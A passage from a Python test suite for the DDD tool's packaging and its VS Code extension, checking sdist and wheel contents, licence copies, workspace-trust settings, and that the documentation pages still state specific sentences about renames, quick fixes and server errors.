        """What replaced the marketplace: the ``.vsix`` still has to reach somebody.

        Removing the publish step must not take the packaging and the upload with it - a
        permanent url needing no account and no network policy exception is the whole of how
        the extension is installed now.
        """
        body = PUBLISH_WORKFLOW.split("\n  extension:\n", 1)[1]
        # Up to the next job, which is the next key at the indentation a job name sits at.
        extension = re.split(r"\n  [a-z][\w-]*:\n", body, maxsplit=1)[0]
        assert "npm run package" in extension, "the release no longer builds the .vsix"
        assert "gh release upload" in extension, (
            "the release no longer attaches the .vsix, so nothing ships the extension"
        )

    def test_the_extension_carries_the_license_it_declares(self) -> None:
        """``vsce`` packages nothing from outside the extension directory, so the root
        LICENSE never reaches the .vsix, and whoever unpacks one would find a licence it
        names and does not carry. The copy beside the manifest has to stay a copy."""
        extension = ROOT / "editors" / "vscode"
        manifest = json.loads((extension / "package.json").read_text(encoding="utf-8"))
        assert manifest["license"] == "MIT"
        shipped = (extension / "LICENSE").read_text(encoding="utf-8").splitlines()
        assert shipped == (ROOT / "LICENSE").read_text(encoding="utf-8").splitlines(), (
            "editors/vscode/LICENSE has drifted from the licence the project is under"
        )

    def test_the_cmake_module_the_documented_cmake_dir_prints_is_shipped(self) -> None:
        """`ddd cmake-dir` is documented, so the module has to travel in the wheel rather
        than existing only in a git checkout."""
        metadata = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        wheel = metadata["tool"]["hatch"]["build"]["targets"]["wheel"]
        for source in ("cmake/Ddd.cmake",):
            assert source in wheel["force-include"], f"{source} is not shipped in the wheel"
            assert (ROOT / source).is_file()

    def test_no_dependency_list_is_both_dynamic_and_static(self) -> None:
        """Declaring a field dynamic *and* stating it is an error the build backend refuses.

        It costs nothing here and fails nothing locally - the tests import the package from
        ``src`` - so it surfaces only when somebody installs the project, which in practice
        means in ci or on a customer's machine.
        """
        metadata = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        project = metadata["project"]
        for field in project.get("dynamic", []):
            assert field not in project, (
                f"'{field}' is listed in [project].dynamic and also stated statically; the "
                f"metadata hook refuses that and every install of this project fails"
            )

    def test_every_requirements_file_is_declared_and_shipped(self) -> None:
        """The dependency lists live in requirements files, read by a metadata hook.

        A file the hook names but the sdist leaves out makes that sdist unbuildable, and the
        failure only shows up for whoever installs from it - which is nobody until a customer
        does.
        """
        metadata = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        hook = metadata["tool"]["hatch"]["metadata"]["hooks"]["requirements_txt"]
        named = list(hook["files"])
        for group in hook["optional-dependencies"].values():
            named.extend(group)
        shipped = metadata["tool"]["hatch"]["build"]["targets"]["sdist"]["include"]
        # The sdist patterns are anchored with a leading slash, so an unanchored name does
        # not also sweep in a same-named file somewhere deeper in the tree.
        shipped = {pattern.lstrip("/") for pattern in shipped}
        for name in named:
            assert (ROOT / name).is_file(), f"{name} is declared but missing from the tree"
            assert name in shipped, f"{name} is not in the sdist, which cannot then be built"

    def test_everything_the_suite_and_the_docs_build_read_travels_in_the_sdist(self) -> None:
        """The include list is the only thing deciding what an sdist carries, and nothing
        builds one until it is too late to notice: ci runs the suite and the documentation
        out of the checkout, where every path is there whether the list names it or not,
        and ``publish.yml`` builds the archive after all of that has already passed. A path
        the list leaves out is therefore found by whoever installs from the archive - the
        evaluator the archive is sent to, or nobody at all.

        Both failures this pins have happened. ``docs/conf.py`` takes its logo and its
        favicon from ``assets/``, which did not travel, and ``-W`` turned the two missing
        images into a failed documentation build; ``.github/workflows/docs.yml``, which the
        tests here read at import, did not travel either, and the suite stopped at
        collection rather than running. Reading the paths out of the sources rather than
        out of a built archive keeps the answer in the ordinary test run, where a new
        ``ROOT / ...`` is answered as it is written.
        """
        metadata = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        patterns = [
            pattern.lstrip("/")
            for pattern in metadata["tool"]["hatch"]["build"]["targets"]["sdist"]["include"]
        ]
        for pattern in patterns:
            assert (ROOT / pattern).exists(), (
                f"the sdist includes {pattern}, which is not in the tree: the pattern is "
                f"misspelled, or names something that has since moved"
            )
        read = {
            name
            for module in sorted((ROOT / "tests").glob("*.py"))
            for name in paths_under_root(module.read_text(encoding="utf-8"))
        }
        read.update(images_the_docs_build_reads())
        # Hatchling writes the build definition into every sdist whatever the list says.
        read.discard("pyproject.toml")
        # Positive control: the loop below passes over an empty set, and the set is built by
        # a regex over the suite's own source - so a change of spelling in how a test names a
        # path would switch this guard off rather than fail it.
        assert read, "no path under the root is recognised in the suite's sources"
        for name in sorted(read):
            assert (ROOT / name).exists(), f"the suite reads {name}, which is not in the tree"
            # A directory travels either whole, under a pattern that covers it, or in the
            # part of it a narrower pattern names - "src" is on the path of the shell
            # transcripts, and "/src/ddd" is what puts it in the archive.
            assert any(
                name == pattern or name.startswith(f"{pattern}/") or pattern.startswith(f"{name}/")
                for pattern in patterns
            ), (
                f"{name} is read here but no sdist pattern carries it, so the suite or the "
                f"documentation build fails for whoever installs from the archive"
            )

    @pytest.mark.parametrize(
        ("name", "without_it"),
        [
            (
                "SECURITY.md",
                "whoever reads the archive has no way of reporting a vulnerability privately",
            ),
            (
                ".dockerignore",
                "an image built from the unpacked archive copies in the compiled pages it holds, "
                "which docker/Dockerfile says the build context never has",
            ),
            (
                ".gitattributes",
                "the unpacked archive put under git on windows checks the image's scripts out "
                "with the crlf endings their shebangs fail on",
            ),
        ],
        ids=["SECURITY.md", ".dockerignore", ".gitattributes"],
    )
    def test_the_sdist_carries_its_policy_and_what_its_builds_are_told(
        self, name: str, without_it: str
    ) -> None:
        """20:M6. The archive is what an evaluator is sent, and it carries ``docker/``, the
        compose file and the pages compiled into ``src/ddd/gui/static``. Three files at the
        root say how the tree is to be built and reported on. None of the suite reads
        ``.dockerignore`` or ``.gitattributes``, so no test above could notice their absence;
        ``SECURITY.md`` is read for its sentences alone, and held here as well, so that its
        place in the archive does not hang on a test of its wording."""
        metadata = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        shipped = {
            pattern.lstrip("/")
            for pattern in metadata["tool"]["hatch"]["build"]["targets"]["sdist"]["include"]
        }
        assert (ROOT / name).is_file(), f"{name} is not in the tree"
        assert name in shipped, f"the sdist leaves out {name}, so {without_it}"

    def test_the_runtime_requirements_are_what_the_package_imports(self) -> None:
        """The three runtime dependencies are a deliberate claim of the start page, so a fourth one
        appearing in requirements.txt has to be a decision rather than a drive-by addition.
        pyelftools was one: it joined when reading ELF images became part of DDD rather than an
        extra, after an old copy already installed in a venv went unnoticed by the extra."""
        listed = {
            re.split(r"[<>=!~ ]", line, maxsplit=1)[0].lower()
            for line in (ROOT / "requirements.txt").read_text(encoding="utf-8").splitlines()
            if line.strip() and not line.startswith("#")
        }
        assert listed == {"pydantic", "jinja2", "pyelftools"}

    def test_the_requirements_name_both_commands_that_read_an_image(self) -> None:
        """20:M12. The comment on pyelftools named ``ddd tool from-elf`` alone, "today", as though
        it were the one reader of an image: ``ddd generate`` given ``--image`` is the other."""
        said = comments_of((ROOT / "requirements.txt").read_text(encoding="utf-8"))
        assert (
            "What DDD reads ELF images and their DWARF with: `ddd tool from-elf`, and `ddd "
            "generate` given `--image`."
        ) in said
        assert "today" not in said

    def test_the_extension_declines_an_untrusted_workspace_and_the_pages_say_why(self) -> None:
        """A description file names the plugins the server runs, and the server imports the
        plugins of every description file it reads at or above an opened file to find the
        project that includes it. Opening a repository is therefore running its python,
        which VS Code's workspace trust exists to gate: the manifest has to opt out of
        restricted mode, and the reader has to be told."""
        manifest = json.loads(
            (ROOT / "editors" / "vscode" / "package.json").read_text(encoding="utf-8")
        )
        assert manifest["capabilities"]["untrustedWorkspaces"]["supported"] is False
        stated = {
            ROOT / "docs" / "editor_integration.rst": (
                "What the server runs",
                "a plugin is imported when its project is read",
            ),
            ROOT / "editors" / "vscode" / "README.md": (
                "## Trust",
                "trust the workspace when you would run its build",
            ),
            ROOT / "docs" / "plugins.rst": ("Naming a plugin runs it",),
            ROOT / "SPEC.md": (
                "Naming a plugin runs its module",
                "reader has trusted, where the editor has such a notion",
            ),
        }
        for page, phrases in stated.items():
            text = page.read_text(encoding="utf-8")
            for phrase in phrases:
                assert phrase in text, (
                    f"{page.name} no longer states the trust boundary: {phrase!r}"
                )


class TestWhichDescriptionAnswersForAFile:
    """10:I2. The server walks to the root and answers from the outermost description that
    includes a file, so a component of a sub-project shows what ``ddd check`` of the top project
    shows. Every page that says how the server finds a file's project says so."""

    STATED: ClassVar[dict[str, tuple[str, tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "checked under the project descriptions of the outermost directory that include it",
                "A description nearer the file that includes it as well is a sub-project of the "
                "outer one and is dropped",
                "A file that is itself a project description is searched for above like any file",
            ),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "checks the file under the project descriptions of the outermost directory that "
                "include it",
                "A description nearer the file that includes it as well is a sub-project of the "
                "outer one and is dropped",
                "A file that is itself a project description is searched for above like any file",
            ),
        ),
        "editors/vscode/README.md": (
            (ROOT / "editors" / "vscode" / "README.md").read_text(encoding="utf-8"),
            (
                "checked through the outermost project description above it that includes it",
                "a project description no description above includes is checked as the project "
                "it is",
            ),
        ),
        "docs/faq.rst": (
            (ROOT / "docs" / "faq.rst").read_text(encoding="utf-8"),
            ("checked under the outermost containing project",),
        ),
    }

    @pytest.mark.parametrize("page", sorted(STATED))
    def test_the_page_says_the_outermost_description_answers(self, page: str) -> None:
        text, phrases = self.STATED[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"

    @pytest.mark.parametrize("page", sorted(STATED))
    def test_no_page_still_says_the_nearest_one_answers(self, page: str) -> None:
        said = flattened(self.STATED[page][0])
        for stale in (
            "descriptions of the nearest directory",
            "through the nearest project description",
            "under the nearest containing project",
            "rather than searched for above",
        ):
            assert stale not in said, f"{page} still says: {stale!r}"


class TestWhatARenameReaches:
    """10:I3. A rename reaches every project holding a file it rewrites, until none is new, so a
    component linked into two images, both found for it, is renamed with the readers of both;
    and where a project the file it starts from is not in uses the name or holds a file that did
    not load, the refusal names that project's image, or its description. Every page that says
    what a rename reaches says so."""

    REACHED: ClassVar[str] = (
        "then every project holding a file their edits rewrite, until none is new. A component "
        "linked into two images is in two projects where both are found for it"
    )
    FOUND: ClassVar[str] = (
        "by their build records, or, where no record claims it, by the search above it - and a "
    )
    ASKED: ClassVar[str] = (
        "Every project the rename reaches is asked each refusal above before anything is "
        "written. Where a project the file it starts from does not belong to already uses the "
        "name, declares the type an external one, or holds a file that did not load, or loaded "
        "with an error that stops the project being analysed, the refusal names that project's "
        "image, or its description where no build record names it"
    )
    UNSAVED: ClassVar[str] = (
        "unsaved changes are refused naming the file that holds them, wherever it is."
    )
    """What SPEC 7.2 and the editor page say in the same words: how far a rename reaches, where
    it finds the images, which refusals each project it reaches is asked, and what a refusal
    from another image names."""

    FINDS: ClassVar[str] = (
        "as long as the server finds both images for it: through their build records, or, "
        "without records, through a project description above it."
    )
    """The extension's README words how a rename finds the second image of a file."""

    STATED: ClassVar[dict[str, tuple[str, tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "renaming an object, a declared type or a declared constant everywhere the "
                "projects it reaches write it - ",
                "or one a project it reaches already uses, whether for another object",
                "A rename reaches every project that holds a file it rewrites: the projects the "
                f"file it starts from belongs to, {REACHED} as below - {FOUND}rename that rewrites "
                "it then rewrites the readers of both images, whichever of the two the file it "
                "starts from is in; reaching only the projects of that file would leave the other "
                f"image reading a name nothing declares. {ASKED}; {UNSAVED}",
            ),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "or one a project it reaches already uses - for another object",
                "A constant is refused the name of a structure's member too, which the header's "
                "definition of the constant would replace where the structure declares it; a "
                "variable, a type or an enum may take one. A scalar type's name is refused to a "
                "variable, a constant or a type by DDD's own rule, which keeps a project's types "
                "in one namespace with its variables and its constants - no generated file holds "
                "it, so c's namespace is not the reason given.",
                "and one a project it reaches already declares as a section: the format permits "
                "two",
                "or one a project it reaches already declares as a raster, is refused",
                "It is refused, naming the file, while a file of a project it reaches does not "
                "load at all, and for no lesser error of a file - ",
                "A rename reaches every project that holds a file it rewrites: the projects of the "
                f"file it starts from, {REACHED}, as *Which project a file belongs to* below says "
                f"- {FOUND}variable it writes is then renamed in the readers of both images, "
                "whichever of the two the file the rename starts from is in; so is a type, a "
                "constant, a section, a raster or a unit that a file of both spells. "
                f'{ASKED} - asked from one image, a name "already declared by this project" in '
                f"the other sends the reader looking in the wrong one; {UNSAVED}",
            ),
        ),
        "editors/vscode/README.md": (
            (ROOT / "editors" / "vscode" / "README.md").read_text(encoding="utf-8"),
            (
                "spelling it - in every project holding a file the rename rewrites, so a "
                "component linked into two images is renamed with the readers of both, whichever "
                f"image the file you start from is in, {FINDS} A name c reserves, one that is not "
                "a usable identifier, or one a project it reaches already declares is refused "
                "with the reason rather than half applied, naming the image it comes from - or its "
                "project description, without a build record - when that is not yours. An "
                "external type is not renamed at all, its name being the one the header defining "
                "it spells, and that refusal names the image too where a project the rename "
                "reaches declares the type so.",
            ),
        ),
    }

    @pytest.mark.parametrize("page", sorted(STATED))
    def test_the_page_says_a_rename_reaches_every_project_holding_a_file_it_rewrites(
        self, page: str
    ) -> None:
        text, phrases = self.STATED[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"

    @pytest.mark.parametrize("page", sorted(STATED))
    def test_no_page_still_says_a_rename_stays_in_one_project(self, page: str) -> None:
        said = flattened(self.STATED[page][0])
        for stale in (
            "everywhere the project writes it",
            "or one the project already uses",
            "only while a file of the project does not load at all",
            "or one the project already declares is refused",
            "one the project already declares as a section",
            "the project already declares as a raster",
            "every project holding one of theirs in turn",
            "is in two projects, so a",
            "whichever image the file you start from is in. A name",
            "the refusal names that image.",
            "naming the image it comes from when that is not yours",
        ):
            assert stale not in said, f"{page} still says: {stale!r}"


class TestWhatARenameIsRefusedFor:
    """10:I4. A rename is planned from the disk, so it is refused, naming the document, while an
    open document of a project it reaches holds what its file does not, and when it
    would rewrite nothing. The three pages that list the refusals say so."""

    OPEN: ClassVar[str] = (
        "while an open document of a project it reaches holds what its file on disk does not"
    )
    EMPTY: ClassVar[str] = "when it would rewrite nothing"
    PHRASES: ClassVar[dict[str, tuple[str, tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                f"A rename is refused as well, naming the document, {OPEN}, since the rename is "
                "planned from the files and a mention typed and not saved is one it cannot see; "
                "and it is refused when it would rewrite nothing, which an editor applies "
                "without a word.",
            ),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                f"A rename is refused as well, naming the document, {OPEN}, since the rename is "
                "planned from the files and a mention typed and not saved is one it cannot see; "
                "and it is refused when it would rewrite nothing, which an editor applies "
                "without a word. Fix or save the file and ask again.",
            ),
        ),
    }

    @pytest.mark.parametrize("page", sorted(PHRASES))
    def test_the_page_says_when_a_rename_is_refused_for_what_it_cannot_see(self, page: str) -> None:
        text, phrases = self.PHRASES[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"


class TestWhatARenameIsRefusedForWithNoProject:
    """10:I5. With no project known, a rename of anything but a local variable is refused, saying
    so, and a rename of anything but a local variable that needs a description which could not be
    read is refused naming it and why, a local's rewriting its own file alone. The three pages
    that list the refusals say so, and the editor page's first sentence on the rename no longer
    promises every file where no project is known."""

    ALONE: ClassVar[str] = (
        "a component that no build record claims, that no description above it includes and "
        "that declares no project itself is read on its own"
    )
    PHRASES: ClassVar[dict[str, tuple[str, tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "A rename of anything but a local variable is refused as well, saying that no "
                f"project is known, while none is: {ALONE}, and renaming what it shares would "
                "rewrite that one file and leave every other file spelling the name holding it.",
                "And a rename of anything but a local variable is refused, naming the "
                "description and why, where a description it needs could not be read - one a "
                "plugin stops, whether a build record names it or the search above a file found "
                "it: the files it holds would be rewritten for no image, and the others left "
                "reading a name nothing declares, where a local variable's rewrites the one file "
                "that spells it, whichever image holds that file.",
            ),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "A rename of anything but a local variable is refused as well, saying that no "
                f"project is known, while none is: {ALONE}, and renaming what it shares would "
                "rewrite that one file and leave every other file spelling the name holding it. "
                "Put a project file above it that includes it, or configure the build.",
                "And a rename of anything but a local variable is refused, naming the "
                "description and why, where a description it needs could not be read - one a "
                "plugin stops, whether a build record names it or the search above a file found "
                "it: the files it holds would be rewritten for no image, and the others left "
                "reading a name nothing declares, where a local variable's rewrites the one file "
                "that spells it, whichever image holds that file.",
                "across as many files as that takes once the server knows the project holding "
                "them - a ``local`` variable needs none.",
            ),
        ),
    }

    @pytest.mark.parametrize("page", sorted(PHRASES))
    def test_the_page_says_when_a_rename_is_refused_with_no_project_known(self, page: str) -> None:
        text, phrases = self.PHRASES[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"

    def test_the_changelog_refuses_no_locals_rename_for_a_description_it_could_not_read(
        self,
    ) -> None:
        """A local is spelled in the file declaring it and nowhere else, all its rename rewrites, so
        no image is left half renamed."""
        said = flattened(CHANGELOG)
        assert "a local variable's too" not in said
        assert (
            "every rename but a local variable's is refused, naming the description and why, "
            "since the files it holds would be rewritten for no image, where a local variable is "
            "spelled in its own file alone, whichever image holds it." in said
        )

    def test_the_editor_page_wraps_the_sentence_after_the_drift_one_to_its_width(self) -> None:
        """The sentence on an open document that differs was wrapped short, ending a line after
        'planned from'."""
        assert (
            "since the rename is planned from the files and a\nmention typed" in EDITOR_INTEGRATION
        )


class TestWhatTheQuickFixesAnswerWhileAFileDidNotLoad:
    """10:I6. While a file of the project did not load, a request for the quick fixes is answered
    with none rather than with an error, which a client shows as a failed request at every move
    of the caret; the reason is that file's own finding, and the log says it once. The three
    pages that list the refusals say so, and SPEC and the editor page say where the reason is."""

    PHRASES: ClassVar[dict[str, tuple[str, tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "In the second state a request for the quick fixes, which a client makes at every "
                "move of the caret, is answered with none rather than with an error: the reason "
                "is in the finding of the file that did not load, or loaded with an error, and "
                "the server's log says it once, and "
                "again only once the project has been read whole and is found broken anew.",
            ),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "In the second state a request for the quick fixes, which the editor makes at "
                "every move of the caret, is answered with none rather than with an error, which "
                "it would show as a failed request each time: an empty lightbulb in such a "
                "project has its reason in the finding of the file that did not load, or "
                "loaded with an error, and in the server's log, which says it once for as long as "
                "it stands.",
            ),
        ),
    }

    @pytest.mark.parametrize("page", sorted(PHRASES))
    def test_the_page_says_what_the_quick_fixes_answer_while_a_file_did_not_load(
        self, page: str
    ) -> None:
        text, phrases = self.PHRASES[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"

    def test_the_readme_no_longer_says_the_quick_fixes_are_refused_while_a_file_did_not_load(
        self,
    ) -> None:
        assert (
            "moved a declaration they would touch or while a file of the project did not load"
            not in flattened(README)
        )


class TestWhatTheLastSmallSentencesOfTheEditorSay:
    """10:M12 and the items earlier parts routed to the last: a unit's rename is refused where a
    file no longer holds the unit, and the editor's plan and the page's agree for one project
    alone."""

    UNIT_MOVED: ClassVar[str] = (
        "A file that no longer holds the unit where the project was read - an open document "
        "with unsaved changes that moved or respelled it, or a closed file changed on disk "
        "since - refuses it as well, naming the file."
    )
    TWO_PLANS: ClassVar[str] = (
        "Both are the plans ``ddd gui`` previews and applies, made as text edits: for one "
        "project the editor and the page do the same, but the page plans over the one project it "
        "is open on and the editor's rename over every image it reaches, so across images the "
        "editor's reaches files the page's does not; a plan that is refused is not offered."
    )

    def test_the_editor_page_says_when_a_unit_s_rename_is_refused_for_a_moved_file(self) -> None:
        said = flattened(EDITOR_INTEGRATION)
        assert ("because renaming may be how such a mistake is fixed. " + self.UNIT_MOVED) in said

    def test_the_editor_page_says_how_far_the_editor_and_the_page_agree(self) -> None:
        said = flattened(EDITOR_INTEGRATION)
        assert self.TWO_PLANS in said
        assert "so the editor and the page never disagree about what either does" not in said


class TestWhatADefectOfTheServerCosts:
    """10:I13. A message the server fails on through a defect of its own costs that answer and
    not the session: a request is answered with the internal error and a notification with
    nothing, the trace going to the server's log, and the editor page says how a client shows
    it. A record naming its project by a relative path is skipped, and why announced, as any
    record the server cannot use is."""

    PHRASES: ClassVar[dict[str, tuple[str, tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "A message the server fails to answer through a defect of its own does not stop "
                "it either: a request is answered with the protocol's internal error, a "
                "notification with nothing, and the trace is written to the server's standard "
                "error, which is its log.",
                "or naming a check this version has not got or its project by a relative path, "
                "which a build never writes, is skipped and the reason announced with them.",
            ),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "A request the server fails on, through a defect of its own rather than anything "
                "in the files, is answered with the protocol's internal error, and the session "
                "goes on with every finding on screen. A client shows such a request as a failed "
                "request - VS Code with a notification - and the trace is in the server's log, "
                "its standard error, which VS Code shows in the **DDD** output channel.",
                "a record written by a newer DDD, that names a check this version of DDD has not "
                "got, or that names its project by a relative path, which a build never writes, "
                "is skipped and the reason announced with it",
            ),
        ),
    }

    @pytest.mark.parametrize("page", sorted(PHRASES))
    def test_the_page_says_what_a_defect_of_the_server_costs(self, page: str) -> None:
        text, phrases = self.PHRASES[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"


class TestAQuickFixUnderAMovedBufferAndAcrossImages:
    """10:M2 and 10:M3. A quick fix is not offered, rather than refused or performed in part,
    while a buffer has moved a declaration its edit would touch; it is offered once over every
    image holding the document, a value it sends out reaching every image holding a file it writes;
    and a unit's rename is refused naming both images where two would rewrite a units file two
    ways. SPEC 7.2 and the editor page say so."""

    MOVED: ClassVar[str] = (
        "while an open document has unsaved changes that moved a declaration the edit would "
        "touch, or a closed file changed on disk since the project was read has moved one, and "
        "while a file of the project did not load, or loaded with an error that stops the "
        "project being analysed."
    )
    CLOSED: ClassVar[str] = (
        "A rename refused for a closed file changed on disk says so, and goes through once the "
        "server has read the project again: at the next open or save of a document, or when the "
        "editor reports the change."
    )
    FIRST: ClassVar[str] = (
        "In the first state a quick fix is not offered rather than offered for the declarations "
        "a buffer, or a closed file changed on disk, left in place, and nothing is said: a "
        "buffer is the reader's own, and saving it brings the fix back, as the server's reading "
        "the file again does for the other."
    )
    ACROSS: ClassVar[str] = (
        "A quick fix is offered once however many projects holding the document offer it, and a "
        "fix sending the declaration's own answer out - its value applied to the other "
        "declarations of the object, or a key taken out of them - reaches the declarations of "
        "each of those projects, and of every project holding a file it writes, until none is "
        "new, as a rename does."
    )
    NEITHER: ClassVar[str] = (
        "Where two of them offer one fix under one title with different edits, it is not offered; "
        "and every fix is withheld where one reaches a project holding a file that did not load, "
        "or loaded with an error that stops the project being analysed, or a description, beyond "
        "the document's own projects, that cannot be read."
    )
    TWO_WAYS: ClassVar[str] = (
        "A unit's rename is refused as well, naming both, where two projects it reaches would "
        "rewrite a units file they share two ways: the one listing the unit renamed onto merges "
        "the old spelling into it, and the other respells it."
    )
    PHRASES: ClassVar[dict[str, tuple[str, tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "A rename is also refused, naming the file, and a quick fix is not offered, in two "
                "states where the project the edit would be computed from is not the project on "
                f"disk: {MOVED} Neither is performed in part. {FIRST} {CLOSED} In the second state "
                "a request for the quick fixes",
                f"{ACROSS} {NEITHER}",
                "A fix renaming a unit is the rename of that unit (`F2`), over every project it "
                "reaches, and is not offered where that rename is refused.",
                f"wherever it is. {TWO_WAYS}",
            ),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "A variable's, a type's, a constant's, a section's or a raster's rename is also "
                "refused - naming the file, and before anything is written - and a quick fix "
                "below is not "
                "offered, while the project on disk is not the project the edit would be computed "
                f"from: {MOVED}",
                f"exactly that key. {FIRST} {CLOSED} In the second state",
                "A component linked into two images is in two projects, and a fix the two offer "
                "alike is offered once. A fix sending this declaration's value out, or taking a "
                "key out of the others, reaches the declarations of both images, and of every "
                "image holding a file it writes, until none is new, as a rename does. Where two "
                "images offer one fix under one title with different edits - two values one type "
                "states in two images, say - neither is offered; and every fix is withheld where "
                "one reaches an image holding a file that did not load, or loaded with an error "
                "that stops the project being analysed, or a description, beyond the document's "
                "own images, that cannot be read.",
                "The rename is the one ``F2`` makes from the unit, over every image it reaches, "
                "and is not offered where that rename is refused; the unit is added only where "
                "every image planning it adds it to the same file, since an image holding both "
                "files would list it twice.",
                "It is refused, naming the file, while a file of a project it reaches does not "
                "load at all, and for no lesser error of a file - a unit listed twice",
                f"wherever it is. {TWO_WAYS}",
            ),
        ),
        "CHANGELOG.md": (
            CHANGELOG,
            (
                "Every fix is withheld where one reaches a project holding a file that did not "
                "load, or loaded with an error that stops the project being analysed, or a "
                "description beyond the document's own that cannot be read;",
                "or a file of another image that did not load, or loaded with an error that stops "
                "the project being analysed, is dealt with there first,",
                "declares the type an external one or holds a file that did not load, or loaded "
                "with an error that stops the project being analysed, the refusal names its image,",
            ),
        ),
    }

    @pytest.mark.parametrize("page", sorted(PHRASES))
    def test_the_page_says_what_a_quick_fix_reaches_and_withholds(self, page: str) -> None:
        text, phrases = self.PHRASES[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"

    @pytest.mark.parametrize("page", sorted(PHRASES))
    def test_no_page_still_says_the_quick_fixes_are_refused_under_a_moved_buffer(
        self, page: str
    ) -> None:
        said = flattened(self.PHRASES[page][0])
        for stale in (
            "A rename and the quick fixes are also refused, naming the file",
            "rename, and every quick fix below, is also refused",
            "A rename and the quick fixes are refused outright",
            "Both are refused whole rather than performed in part",
            "It is refused, naming the file, only while a file of a project it reaches",
            "and while a file of the project reported an error that stopped it being read",
            "while a file of the project did not load a rename is refused the same way",
        ):
            assert stale not in said, f"{page} still says: {stale!r}"


class TestWhatAMalformedRequestIsAnswered:
    """10:M1. A request whose parameters are not the shape its method takes is refused with the
    invalid-parameters error naming what is wrong, and a notification is answered with nothing:
    SPEC 7.2 says which shapes those are."""

    def test_spec_says_what_a_malformed_request_is_answered(self) -> None:
        assert (
            "a request whose parameters are not the shape its method takes - a field of another "
            "type than the protocol gives it, a position before the start of the document, a uri "
            "whose path holds a null character - is answered with the invalid-parameters error "
            "naming what is wrong, while a notification is answered with nothing, which is what a "
            "notification always gets."
        ) in flattened(SPEC)


class TestWhatAQuickFixReadsThroughAType:
    """10:I8. A declaration naming a declared type states, as the checker reads it, every key the
    type fixes: the producing component's value is the one its type states, and no key is offered
    for removal while a type states it. SPEC 7.2 and the editor page say so."""

    PHRASES: ClassVar[dict[str, tuple[str, tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "including removing a key the others do not have - a declaration naming a "
                "declared type having every key the type fixes, as the checks read it - which "
                "change descriptions and never the code of the components that read the variable",
            ),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "the type fixes its ``datatype``, ``unit``, ``conversion`` and ``limits``, which "
                "may not be stated beside the ``typename``, so none of them is offered to it, and "
                "spreading one of them to the other declarations leaves it out.",
                "It states them all the same, as the checker reads it: the producing component's "
                "value is the one its type states, where it names one, and no key is offered for "
                "removal while a type one of the declarations names states it, since that "
                "declaration would go on stating it and the removal would settle nothing.",
            ),
        ),
    }

    @pytest.mark.parametrize("page", sorted(PHRASES))
    def test_the_page_says_a_type_states_what_it_fixes(self, page: str) -> None:
        text, phrases = self.PHRASES[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"

    def test_the_editor_page_no_longer_counts_three_keys_a_type_fixes(self) -> None:
        assert "so none of the three is offered to it" not in flattened(EDITOR_INTEGRATION)


class TestWhichQuickFixIsPreferred:
    """The editor's preferred fix is the one the ownership rule orders first, and none where that
    one is not offered, rather than the next in the list, nor where the variable has two producers
    or none and so no owner. The editor page says so."""

    def test_the_editor_page_says_which_fix_is_preferred(self) -> None:
        assert (
            "The fixes are listed by which component owns the variable: a component that reads "
            "it is offered the producer's value first, and the producer its own, sent out. The "
            "first is marked as the preferred fix, the one the editor's automatic fix applies, "
            "only where it goes the owner's way: where that way is not offered, none is marked, "
            "rather than the other way round, and none is where two components write the "
            "variable, or none does, which leaves it no owner."
        ) in flattened(EDITOR_INTEGRATION)

    def test_the_editor_page_no_longer_hands_the_place_down_the_list(self) -> None:
        said = flattened(EDITOR_INTEGRATION)
        assert "the next one in the list takes the preferred place" not in said
        assert (
            "so it is not offered. A fix that reaches several declarations is offered for those "
            "that load."
        ) in said


class TestWhatAQuickFixTitleSays:
    """Every reconcile fix says in its title that the code of the readers is not touched, the
    editor's as the page's, and the two pages that say what such a title says, say so - of the
    reconcile fixes, and not of the identity and vocabulary fixes the editor page goes on to."""

    PHRASES: ClassVar[dict[str, tuple[str, str, tuple[str, ...]]]] = {
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            "They change descriptions: the code of the components that read the variable is not "
            "touched, and the title of each fix reconciling a ``definition-mismatch`` says so, as "
            "the one a finding of ``ddd gui`` carries does.",
            (
                "the title of the fix a finding of ``ddd gui`` carries says so",
                "and the title of each fix says so",
            ),
        ),
    }
    """Each page, what it says now, and what it said before: of the page's fix alone, then of
    every fix the page names."""

    @pytest.mark.parametrize("page", sorted(PHRASES))
    def test_the_page_says_each_fix_s_title_says_so(self, page: str) -> None:
